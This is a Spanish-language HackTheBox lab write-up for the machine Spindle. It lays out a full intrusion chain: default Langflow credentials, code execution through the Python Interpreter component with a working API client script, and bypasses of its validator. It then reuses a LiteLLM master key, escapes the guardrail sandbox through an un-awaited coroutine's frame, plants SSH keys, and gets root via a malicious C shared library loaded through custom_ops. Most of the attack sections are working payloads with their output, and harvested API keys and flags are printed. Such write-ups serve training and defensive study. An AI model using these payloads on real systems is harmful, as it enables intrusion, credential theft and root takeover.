# Writeup: HackTheBox Spindle

Cadena completa de explotación de la máquina Spindle de HackTheBox, desde el componente Python Interpreter de Langflow hasta acceso root, mediante un path unit de systemd y una biblioteca `.so` cargada a través de `custom_ops`.

| Máquina | Fecha | user.txt | root.txt |
| --- | --- | --- | --- |
| Spindle | 2026-12-16 | ee8aa5c751fac1a2b61f1102f1a0701a | 2867daf2082641ccc3f38a4b8c04003f |

> Nota: las evidencias se muestran como salida textual de los comandos ejecutados. La IP de la máquina cambia en cada instancia; en esta sesión fue `10.129.239.225`. Los archivos locales que aparecen en algunos comandos se crean en el propio writeup.

**Datos de la instancia:**

- IP: `10.129.239.225` (vhost `spindle.htb`).
- Sistema: Ubuntu (OpenSSH 10.2p1 Ubuntu 2ubuntu3.8, nginx 1.28.3 Ubuntu), hostname `spindle`.
- Superficie: SSH en el puerto 22 y nginx en el 80, que sirve la interfaz de Langflow. El resto de la pila (gateway LiteLLM y servidor de inferencia) escucha solo en el bridge de docker o en el loopback del host, por lo que el escaneo externo parece mínimo y la ruta real atraviesa el contenedor.

**Arquitectura (reconstruida durante la ruta):**

```mermaid
flowchart TD
    VPN([VPN]) --> NGINX["nginx :80<br/>301 a http://spindle.htb/"]
    NGINX -->|"proxy al 7860 (docker-proxy)"| LF

    subgraph C["Contenedor langflow (172.17.0.2, uid 1000)"]
        LF["gunicorn + Langflow 1.10.0 :7860<br/>4 workers, Debian 13"]
        OAI["Componentes OpenAI<br/>apuntan a http://172.17.0.1:4000/v1"]
        LF --- OAI
    end

    LF -->|"Flujo con Python Interpreter<br/>RCE en el contenedor"| LL

    subgraph H["Host spindle"]
        LL["LiteLLM gateway<br/>172.17.0.1:4000, uid 1001 litellm"]
        LL -->|"POST /guardrails/test_custom_code<br/>master key del env del contenedor<br/>escape del sandbox por frame de coroutine sin await"| U["RCE como litellm@spindle<br/>/home/litellm/user.txt"]
        U -->|"escalada: path unit + custom_ops"| PC["PathChanged=<br/>/var/lib/spindle/models/current/manifest.json<br/>escribible por litellm"]
        PC --> LD["spindle-model-loader.service<br/>root, oneshot: systemctl restart"]
        LD --> MS["spindle-model-server.service (root)<br/>model_server.py en 127.0.0.1:11434"]
        MS -->|"_load() registra manifest custom_ops<br/>register_custom_ops_library()"| SO["dlopen de un .so propio<br/>el constructor corre como root"]
    end

    SO --> ROOT(["root<br/>/root/root.txt"])

    classDef entry fill:#1f6feb,stroke:#0b3d91,color:#fff
    classDef vuln fill:#d29922,stroke:#7a5a00,color:#000
    classDef win fill:#2da44e,stroke:#116329,color:#fff
    class VPN,NGINX entry
    class LF,LL,PC,SO vuln
    class U,ROOT win
```

| Servicio | Puerto | Tecnología | Rol |
| --- | --- | --- | --- |
| SSH | 22 | OpenSSH 10.2p1 | acceso interactivo; `PermitRootLogin yes` |
| nginx | 80 | nginx 1.28.3 | front; redirige con 301 a `spindle.htb` y sirve la interfaz de Langflow |
| Langflow | 127.0.0.1:7860 (docker-proxy -> 172.17.0.2:7860) | Langflow 1.10.0, gunicorn con 4 workers | orquestador de flujos de IA; Python Interpreter permite ejecución de código |
| LiteLLM | 172.17.0.1:4000 (solo bridge de docker) | LiteLLM proxy (venv en /opt/litellm, python3.12) | gateway de modelos; guardrails de código personalizado |
| model_server | 127.0.0.1:11434 | Flask y onnxruntime, corre como root | inferencia de `spindle-distilgpt2` (ocupa el puerto de ollama, que es un señuelo) |

---

# Parte 1: Reconocimiento

## Escaneo de puertos

```
nmap -Pn --top-ports 1000 --min-rate 3000 10.129.239.225

PORT     STATE    SERVICE
22/tcp   open     ssh
80/tcp   open     http
1002/tcp filtered windows-icfw
2041/tcp filtered interbase
6129/tcp filtered unknown
8002/tcp filtered teradataordbms
```

Detección de servicios:

```
nmap -Pn -p22,80 -sV -sC 10.129.239.225

22/tcp open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.8 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.28.3 (Ubuntu)
|_http-title: Did not follow redirect to http://spindle.htb/
```

Los cuatro puertos filtrados corresponden a reglas del firewall del host y no aportan información. Lo relevante es que solo los puertos 22 y 80 responden desde la VPN.

> Nota: igual que en Stream, un `-p-` agresivo desde la máquina local no terminó (se canceló a los 30 minutos). El barrido completo de los 65535 puertos se realizó desde dentro del contenedor langflow, con sockets secuenciales en Python (timeout de 0.4 s): contra la IP del bridge `172.17.0.1` solo responden los puertos 22, 80 y 4000. Los escaneos con threads produjeron falsos negativos (puertos abiertos conocidos que no se reportaron), por lo que conviene usar el modo secuencial.

## El vhost spindle.htb

El puerto 80 responde con un 301 a `http://spindle.htb/`. Con el Host correcto (o una entrada en `/etc/hosts`) aparece la interfaz de **Langflow**. Una vez obtenido un token (Parte 2), se descarga la especificación de la API:

```
curl -s --compressed -H "Host: spindle.htb" -H "Authorization: Bearer $TOK" \
  http://10.129.239.225/api/v1/openapi.json | \
  python3 -c "import json,sys; print(len(json.load(sys.stdin)['paths']))"
94
```

---

# Parte 2: Langflow, credenciales y contexto

## La cuenta por defecto

Langflow 1.10.0 corre con `AUTO_LOGIN=true` (la interfaz entra directamente como superusuario) y la cuenta de fábrica `langflow/langflow` también autentica contra la API:

```
curl -s --compressed -X POST -H "Host: spindle.htb" -d 'username=langflow&password=langflow' \
  http://10.129.239.225/api/v1/login

{"access_token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9....","refresh_token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...."}
```

> Consideraciones prácticas: el cuerpo del login debe enviarse form-encoded (`application/x-www-form-urlencoded`); con JSON la API responde 422:
>
> ```
> {"detail":[{"type":"missing","loc":["body","username"],"msg":"Field required","input":null},...]}
> ```
>
> Además, el servidor comprime las respuestas con gzip sin declarar `Content-Encoding`, por lo que siempre hace falta `curl --compressed`. Por último, nginx redirige con 301 a `spindle.htb`: se debe usar `-H "Host: ..."` o `-L`.

## Contenido de la instancia

Con el JWT de superusuario se listan 36 flows preexistentes (trabajo previo del creador de la máquina, por ejemplo uno llamado "Spindle Knowledge Base"). Los flows con componente OpenAI apuntan a:

```
api_base: http://172.17.0.1:4000/v1
model:    internal-knowledge
```

Ese destino es el gateway LiteLLM del host (Parte 4). La tabla `message` de la base de datos guarda el chat con el modelo y aporta contexto del entorno: "Inboxespring Networks", alertas de disco al 85% en `/var/lib/spindle/models`, `model_server.py` al 95% de CPU en `srv-inference-01` y un pipeline de inferencia ONNX.

La tabla `user` contiene un único usuario, con un hash bcrypt de costo 12:

```
$2b$12$gxRm.O28yXSzLOMi8f5FrOHb6LrJ4hwDS2VI81mCi4gNoBS5ddB/K
```

Al descifrarlo localmente con python-bcrypt (o con hashcat, modo 3200) se obtiene que la contraseña es `langflow`, la de fábrica. No aporta un acceso nuevo, pero confirma que nadie modificó las credenciales por defecto.

---

# Parte 3: RCE en el contenedor mediante Python Interpreter

## El componente

Langflow incluye un componente **Python Interpreter** (`PythonREPLComponent`, "Run Python code with optional imports") que ejecuta código Python arbitrario dentro del proceso del servidor. Como la API está autenticada con la cuenta por defecto, ya existe ejecución de código en el contenedor; el trabajo consiste en sortear el validador del componente.

Se crea un flow propio (`repl-test-1`) con un único nodo del componente. La ejecución se automatiza con dos llamadas a la API: un `PUT /api/v1/flows/{flow_id}` que fija `python_code` y `global_imports`, y un `POST /api/v1/run/advanced/{flow_id}`. Con `TOK` (el `access_token` del login) y `FID` (el id del flow) en el entorno, el cliente mínimo es:

```python
import json, os, urllib.request

B = "http://10.129.239.225"
TOK = os.environ["TOK"]
FID = os.environ["FID"]
H = {"Host": "spindle.htb", "Authorization": "Bearer " + TOK, "Content-Type": "application/json"}

def req(method, path, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(B + path, data=data, headers=H, method=method)
    return json.load(urllib.request.urlopen(r, timeout=300))

flow = req("GET", f"/api/v1/flows/{FID}")
comp = next(n["data"]["node"] for n in flow["data"]["nodes"] if n["data"].get("type") == "PythonREPLComponent")
comp["template"]["python_code"]["value"] = 'r = os.popen("id; hostname").read(); print(r)'
comp["template"]["global_imports"]["value"] = "os"
req("PUT", f"/api/v1/flows/{FID}", {"name": flow["name"], "description": flow.get("description") or "", "data": flow["data"]})
out = req("POST", f"/api/v1/run/advanced/{FID}", {"inputs": [{"components": ["PythonREPLComponent-test1"], "input_value": "x", "type": "text"}], "outputs": ["PythonREPLComponent-test1"]})
o = out["outputs"][0]["outputs"][0]
print("LOGS:", [l.get("message") for l in o.get("logs", {}).get("results", [])])
print("RESULT:", json.dumps(o.get("outputs", {}).get("results", {}).get("message", {}))[:200000])
```

Para ese código, la respuesta es:

```
LOGS: ["Successfully imported modules: ['os']", 'Code execution completed successfully']
RESULT: {"result": "uid=1000(user) gid=0(root) groups=0(root)\n952f7dc9f296\nPRETTY_NAME=\"Debian GNU/Linux 13 (trixie)\"\nNAME=\"Debian GNU/Linux\"\ndata\nlangflow"}
```

## El validador y sus debilidades

`validate_code_safety` revisa el código fuente del payload y bloquea lo siguiente:

| Bloqueo | Forma de esquivarlo |
| --- | --- |
| sentencias `import` en línea | declarar los módulos en `global_imports` (no tiene lista de permitidos: `os,socket,json,sqlite3,base64,threading` se aceptan todos) |
| literales de texto con dunders (`'__class__'`) | concatenación (`'__import' + '__'`) o payload completo en base64 |
| acceso a atributos dunder | atributos con un solo guion bajo, o el diccionario de builtins real (Parte 5) |
| secuencias de escape `\n` dentro de literales | `chr(10).join([...])` |

Detalles del entorno de ejecución que requirieron tiempo:

- el componente ejecuta con `exec` usando un `locals` separado, por lo que un `def` interno no ve las variables externas (hay que evitar closures);
- `open` y `__import__` están removidos de los builtins del `exec`: para archivos y módulos se usa `os.popen` u `os.open`;
- `os` y módulos similares se importan completos: `os.popen` permite ejecutar comandos de shell dentro del contenedor.

## El contenedor

- Corre como uid 1000 sin capabilities (`CapEff=0`), sin `docker.sock`, sin acceso a internet (el host ejecuta `spindle-egress-block.sh`) y sin binarios de red (ni ssh, ni nc, ni sqlite3): solo dispone de python3.14, curl y node.
- El PID 1 es gunicorn con `langflow run --host 0.0.0.0 --port 7860 --workers 4`.
- Bind mounts relevantes: la base `langflow.db` (664, escribible) y el directorio padre de `langflow/__main__.py` (primitiva de renombrado, probada pero innecesaria).
- El uid 1000 del contenedor corresponde al usuario `spindle` del host: los procesos del contenedor corren con ese usuario en el host.

---

# Parte 4: Secretos del contenedor y gateway LiteLLM

## Las llaves

Dentro del contenedor se encuentran:

| Origen | Secreto | Uso |
| --- | --- | --- |
| variable de entorno `OPENAI_API_KEY` | `sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872` | master key del gateway LiteLLM (rol PROXY_ADMIN) |
| tabla `apikey` de la base de datos (cifrada con Fernet) | `sk-n1-vWUTIp5oyA-xN4o2h2W9PB6Cyq1Unut7iE5vfw1A` | API key de Langflow |
| `/app/data/.cache/langflow/secret_key` | clave Fernet (los bytes más `=`) | descifra la tabla `apikey` |

La master key del gateway es el puente entre el contenedor y el host. El gateway corre en el host como el usuario `litellm` (uid 1001) y atiende en `172.17.0.1:4000`:

```
litellm     1217 /opt/litellm/venv/bin/python3.12 /opt/litellm/venv/bin/litellm --config /opt/litellm/config.yaml --host 172.17.0.1 --port 4000
```

## El endpoint que ejecuta código

Con la master key se obtiene el rol PROXY_ADMIN. Casi todos los endpoints de administración devuelven 500 ("Database not connected": el proxy corre sin base de datos), pero `POST /guardrails/test_custom_code` funciona y ejecuta código Python propio:

```
curl -s -X POST -H 'Authorization: Bearer sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872' \
  -H 'Content-Type: application/json' -d @q.json \
  http://172.17.0.1:4000/guardrails/test_custom_code
```

Con el siguiente cuerpo, guardado en `q.json`:

```json
{
  "custom_code": "def apply_guardrail(inputs, request_data, input_type): ...",
  "test_input": {"model": "internal-knowledge"},
  "input_type": "request",
  "request_data": {"model": "internal-knowledge"}
}
```

El código debe definir `apply_guardrail(inputs, request_data, input_type)` y devolver `{"status": "pass"|"block", ...}`. Restricciones del sandbox (mapeadas con unas 200 pruebas):

- 5 segundos de presupuesto de ejecución por request;
- builtins limitados a `len, str, int, float, bool, list, dict`;
- globals limitados a las primitivas del guardrail: `allow, block, modify, regex_match(_all/_replace/_find_all), json_parse/json_stringify/json_schema_valid, extract_urls, is_valid_url, all_urls_valid, get_url_domain, http_get, http_post, http_request`;
- ningún módulo disponible: `os`, `re`, `json` (el módulo), `asyncio` y `sys` no existen como nombres;
- en la etapa de compilación se bloquean las sentencias `import`, las llamadas a `dir()`, `getattr()` y `os.*`, el acceso a atributos dunder, los literales de texto con dunders y los dunders dentro de f-strings;
- definir la función como `async def` no sirve: el endpoint espera un resultado síncrono y trata la coroutine como "allow" con una advertencia.

> Nota: el build del servidor difiere del wheel público de LiteLLM 1.114.0 (cambian los textos de error y no usa las protecciones de RestrictedPython que incluye el wheel). Todo lo anterior es empírico contra este build.

---

# Parte 5: Escape del sandbox, RCE como litellm y user flag

## La debilidad: una coroutine sin await

`http_get` está definida como `async def`. Si se la invoca SIN `await`, la llamada devuelve una coroutine sin iniciar, y ese objeto expone su frame mediante `cr_frame`. El frame referencia `f_builtins`, que es el diccionario de builtins REAL del proceso (el mismo que el sandbox intentó restringir). Desde ahí se reconstruye todo:

```python
def apply_guardrail(inputs, request_data, input_type):
    c = http_get('http://127.0.0.1:4000/health/liveliness')
    fb = c.cr_frame.f_builtins
    im = fb['__import' + '__']
    o = im('o' + 's')
    r = o.popen('id; hostname; whoami').read()
    return {'status':'pass','details':r}
```

Detalles relevantes:

- `'__import' + '__'` y `'o' + 's'`: la concatenación evita el escáner de literales con dunders del validador;
- `fb['exec']('import os', {})` falla con "__import__ not found": hay que trabajar directamente con el diccionario de builtins;
- `fb['open']` también permite leer y escribir archivos del host;
- el payload del lado de Langflow se codifica en base64 para que el validador de PythonREPL no vea los dunders.

Resultado (la solicitud se envía desde el contenedor con curl a `172.17.0.1:4000`; la ejecución ocurre en el host):

```
{"success":true,"result":{"status":"pass","details":"uid=1001(litellm) gid=1001(litellm) groups=1001(litellm)\nspindle\nlitellm\n"},"error":null,"error_type":null}
```

Se logra ejecución de código como `litellm` en el host.

## De RCE a sesión interactiva

- `sudo -l` para litellm: sin resultados.
- sshd admite autenticación por clave pública (valores por defecto) y `PermitRootLogin yes`; litellm tiene `/bin/bash` y es dueño de su home.
- Hydra con 10 usuarios y 18 contraseñas, incluidas las API keys, no encontró coincidencias. Con `-t 4` falló por "too many connection errors"; con `-t 2 -W 4` corrió sin problemas.

La vía efectiva es plantar una clave SSH pública en `/home/litellm/.ssh/authorized_keys` con el mismo escape de guardrails, cambiando el comando por la escritura de la clave y los `chmod 700/600`. Se genera el par de claves en el atacante:

```
ssh-keygen -t ed25519 -f /tmp/spindle_k -N ''
```

El payload de guardrails que instala la clave es el siguiente, reemplazando `<clave pública>` por el contenido de `/tmp/spindle_k.pub`:

```python
def apply_guardrail(inputs, request_data, input_type):
    c = http_get('http://127.0.0.1:4000/health/liveliness')
    fb = c.cr_frame.f_builtins
    im = fb['__import' + '__']
    o = im('o' + 's')
    op = fb['open']
    d = '/home/litellm/.ssh'
    try:
        o.makedirs(d)
    except Exception:
        pass
    f = op(d + '/authorized_keys', 'w')
    f.write('<clave pública>')
    f.close()
    o.chmod(d, 0o700)
    o.chmod(d + '/authorized_keys', 0o600)
    return {'status':'pass','details':'ok'}
```

Con la clave instalada:

```
ssh -i /tmp/spindle_k litellm@10.129.239.225

uid=1001(litellm) gid=1001(litellm) groups=1001(litellm)
cat /home/litellm/user.txt
ee8aa5c751fac1a2b61f1102f1a0701a
```

El archivo pertenece a `root:litellm` con permisos 640: el grupo ya otorga lectura, por lo que litellm puede leerlo sin inconvenientes.

---

# Parte 6: Escalada a root mediante el path unit y `custom_ops`

## El mecanismo

Reconocimiento de escalada como litellm (sin sudo, sin binarios SUID propios y con la crontab del usuario vacía):

```
systemctl list-unit-files | grep -iE "spindle|model"
# spindle-model-loader.path
# spindle-model-loader.service
# spindle-model-server.service
```

Se identifican tres units encadenados (leídos de `/etc/systemd/system/`):

| Unit | Usuario | Disparo | Función |
| --- | --- | --- | --- |
| `spindle-model-loader.path` | root | `PathChanged=/var/lib/spindle/models/current/manifest.json` | activa el service |
| `spindle-model-loader.service` | root | oneshot | `systemctl restart spindle-model-server.service` |
| `spindle-model-server.service` | root | por el loader (o al arrancar) | `ExecStart=/opt/spindle/model-loader/venv/bin/python3 /opt/spindle/model-loader/model_server.py`, Flask en 127.0.0.1:11434, `Restart=on-failure` |

El directorio vigilado es escribible por litellm:

```
drwxrwx--- 2 litellm litellm 4096 ... /var/lib/spindle/models/current/
```

## El punto de extensión: `custom_ops`

El manifest del modelo en ese directorio:

```json
{
  "name": "spindle-distilgpt2",
  "format": "onnx",
  "model": "model.onnx",
  "source": "SmolLM2-135M-Instruct",
  "revision": "patched-no-kv-cache",
  "runtime": "onnxruntime",
  "inputs": { ... },
  "custom_ops": []
}
```

`model_server.py` (root) lee el manifest en su función `_load()` y registra las bibliotecas de operaciones personalizadas:

```python
def _load():
    global _session, _tokenizer, _model_name

    manifest = json.loads(MANIFEST.read_text())
    if manifest.get("format") != "onnx":
        raise SystemExit("unsupported model format")

    model_path = (PACKAGE / manifest["model"]).resolve()
    if not inside(model_path):
        raise SystemExit("model path escapes package")

    opts = ort.SessionOptions()
    ...
    # por cada entrada de manifest["custom_ops"] (rutas dentro del package):
    #     opts.register_custom_ops_library(str(library))   <- línea 44
```

`register_custom_ops_library` ejecuta un `dlopen` sobre la ruta indicada: cualquier `.so` listado en `custom_ops` ejecuta su constructor como root cuando el servidor arranca. La validación "model path escapes package" solo exige que la ruta resuelva dentro del package, y el package es escribible por litellm.

Antes de tocar el manifest se guarda una copia del original para la limpieza:

```
cp /var/lib/spindle/models/current/manifest.json /tmp/manifest.bak
```

## El payload

El payload en C define un constructor que copia la clave SSH de litellm a `/root/.ssh` y publica el root flag:

```c
#include <stdlib.h>
__attribute__((constructor)) static void spindle_init(void) {
    system("id > /tmp/evil-ran.txt 2>&1");
    system("mkdir -p /root/.ssh && cp /home/litellm/.ssh/authorized_keys /root/.ssh/authorized_keys && chmod 700 /root/.ssh && chmod 600 /root/.ssh/authorized_keys && chown -R root:root /root/.ssh");
    system("cp /root/root.txt /tmp/root.txt 2>/dev/null && chmod 666 /tmp/root.txt 2>/dev/null");
}
```

Guardando el bloque anterior en `/tmp/evil.c`, se compila en el host (gcc está disponible), se copia al directorio vigilado y se reescribe el manifest agregando la operación (el guardado del manifest es lo que activa el path unit):

```
gcc -shared -fPIC -o /var/lib/spindle/models/current/ops.so /tmp/evil.c && echo COMPILED
# COMPILED

python3 - <<'EOF'
import json
p = "/var/lib/spindle/models/current/manifest.json"
m = json.load(open(p))
m["custom_ops"] = ["ops.so"]
json.dump(m, open(p, "w"), indent=2)
print("manifest updated")
EOF
# manifest updated
```

Un segundo después, el journal muestra el ciclo completo y el constructor se ejecuta como root:

```
-rw-r--r-- 1 root root 39 Dec 16 20:55 /tmp/evil-ran.txt
-rw-rw-rw- 1 root root 33 Dec 16 20:55 /tmp/root.txt
uid=0(root) gid=0(root) groups=0(root)
2867daf2082641ccc3f38a4b8c04003f
```

## Verificación con SSH como root

Como `PermitRootLogin yes` está habilitado y el constructor copió la authorized_keys, root puede ingresar directamente con la misma clave:

```
ssh -i /tmp/spindle_k root@10.129.239.225

uid=0(root) gid=0(root) groups=0(root),983(ollama)
spindle
cat /root/root.txt
2867daf2082641ccc3f38a4b8c04003f
cat /home/litellm/user.txt
ee8aa5c751fac1a2b61f1102f1a0701a
```

## Efecto secundario (sin impacto en el resultado)

Tras el `dlopen`, onnxruntime busca el símbolo `RegisterCustomOps` en la biblioteca, no lo encuentra y el servicio falla:

```
Dec 16 20:56:01 spindle python3[86673]:   File "/opt/spindle/model-loader/model_server.py", line 44, in _load
Dec 16 20:56:01 spindle python3[86673]:     opts.register_custom_ops_library(str(library))
Dec 16 20:56:01 spindle python3[86673]: onnxruntime.capi.onnxruntime_pybind11_state.Fail: [ONNXRuntimeError] ... undefined symbol: RegisterCustomOps

● spindle-model-server.service - Spindle model inference server
     Active: activating (auto-restart) (Result: exit-code) ...
    Process: 86688 ExecStart=/opt/spindle/model-loader/venv/bin/python3 /opt/spindle/model-loader/model_server.py (code=exited, status=1/FAILURE)
```

El constructor ya se había ejecutado antes del error (por eso existen los flags), y `Restart=on-failure` reintenta el arranque de forma repetida, volviendo a ejecutar el constructor cada vez. Para la limpieza basta con restaurar el manifest (Parte 7).

> Lección técnica: con `dlopen`, el código de la biblioteca se ejecuta antes de que se valide su contenido. Una operación personalizada que "falla" igualmente ejecutó su constructor.

---

# Parte 7: Limpieza y verificación

Como root, se restaura el manifest desde la copia previa (esto dispara un último reinicio limpio mediante el path unit) y se eliminan todos los artefactos:

```
cp /tmp/manifest.bak /var/lib/spindle/models/current/manifest.json
# RESTORED
# custom_ops: []
# HEALTH after 3 polls: {"status":"ok"}
# systemctl is-active spindle-model-server -> active

rm -f /var/lib/spindle/models/current/ops.so /tmp/evil.c /tmp/evil-ran.txt /tmp/root.txt /tmp/manifest.bak
rm -f /root/.ssh/authorized_keys
rm -rf /home/litellm/.ssh
```

Verificación del estado de la pila:

```
curl -s http://127.0.0.1:11434/health
{"status":"ok"}

curl -s -H "Authorization: Bearer sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872" \
  http://172.17.0.1:4000/v1/models
{"data":[{"id":"internal-knowledge","object":"model","created":1677610602,"owned_by":"openai"}],"object":"list"}

# nginx :80 con Host: spindle.htb sirve nuevamente la interfaz
# systemctl is-active spindle-model-server litellm nginx containerd docker -> active x5
```

Del lado de Langflow se eliminó el flow de pruebas creado durante la ruta (`repl-test-1`):

```
{"message":"Flow deleted successfully"}
```

La lista de flows quedó idéntica al volcado del reconocimiento inicial (36 flows, mismos ids). La instancia quedó en su estado original, sin claves SSH plantadas ni artefactos en `/tmp`.

---

# Resumen de la máquina

## Flags

| Flag | Ruta | Valor |
| --- | --- | --- |
| user.txt | `/home/litellm/user.txt` | ee8aa5c751fac1a2b61f1102f1a0701a |
| root.txt | `/root/root.txt` | 2867daf2082641ccc3f38a4b8c04003f |

## Credenciales y secretos encontrados

| Origen | Usuario | Secreto | Observación |
| --- | --- | --- | --- |
| Langflow por defecto (AUTO_LOGIN, autorización desactivada) | langflow | langflow | JWT de superusuario vía /api/v1/login (form-encoded) |
| variable de entorno del contenedor y litellm.service | master key de LiteLLM | sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872 | rol PROXY_ADMIN en el gateway del host |
| tabla `apikey` de la base de Langflow (Fernet) | API key de Langflow | sk-n1-vWUTIp5oyA-xN4o2h2W9PB6Cyq1Unut7iE5vfw1A | clave Fernet en /app/data/.cache/langflow/secret_key |
| tabla `user` de la base de Langflow | langflow | bcrypt, equivale a langflow | contraseña por defecto, descifrada localmente |
| clave ed25519 plantada (/tmp/spindle_k) | litellm y root | par de claves | /bin/bash y home propio; PermitRootLogin yes |

## Cadena de ataque

```mermaid
flowchart TD
    A["nmap: puerto 80<br/>spindle.htb, Langflow 1.10.0<br/>API con langflow/langflow"] --> B["Flow con Python Interpreter<br/>global_imports sin lista de permitidos<br/>RCE uid 1000 en el contenedor"]
    B --> C["Variable OPENAI_API_KEY<br/>master key de LiteLLM<br/>172.17.0.1:4000, rol PROXY_ADMIN"]
    C --> D["POST /guardrails/test_custom_code<br/>sandbox sin módulos"]
    D --> E["Coroutine sin await<br/>cr_frame.f_builtins, __import__('os')<br/>RCE como litellm en el host"]
    E --> F["authorized_keys plantada<br/>SSH como litellm, user.txt"]
    F --> G["Path unit sobre manifest.json<br/>escribible por litellm<br/>reinicio de model_server como root"]
    G --> H["manifest custom_ops<br/>register_custom_ops_library<br/>dlopen de ops.so, constructor como root"]
    H --> I(["SSH como root<br/>PermitRootLogin yes, /root/root.txt"])

    classDef step fill:#1f6feb,stroke:#0b3d91,color:#fff
    classDef vuln fill:#d29922,stroke:#7a5a00,color:#000
    classDef win fill:#2da44e,stroke:#116329,color:#fff
    class A,C step
    class B,D,E,G,H vuln
    class F,I win
```

## Lecciones

- Un framework de flujos con "Python Interpreter" y credenciales de fábrica equivale a ejecución remota de código por diseño; el validador de código del componente es solo cosmético (`global_imports` no tiene lista de permitidos).
- Las llaves del entorno del contenedor cruzan la frontera entre contenedor y host: la master key del gateway en el entorno de Langflow otorgaba rol de administrador en el proxy del host.
- Un sandbox que entrega primitivas asíncronas (`http_get`) y no impide las coroutines sin await expone su frame y, con él, los builtins reales del proceso.
- Un manifest con `custom_ops: []` es un punto de extensión explotable: combinado con un path unit que reinicia un servicio root al cambiar el archivo, una escritura de litellm se convierte en ejecución de código como root.
- Con `dlopen`, el constructor se ejecuta antes de cualquier validación: el error posterior de onnxruntime (undefined symbol) oculta que el payload ya se ejecutó.
- El puerto 11434 de ollama era un señuelo: quien respondía era un Flask propio corriendo como root, y ese proceso era el objetivo.
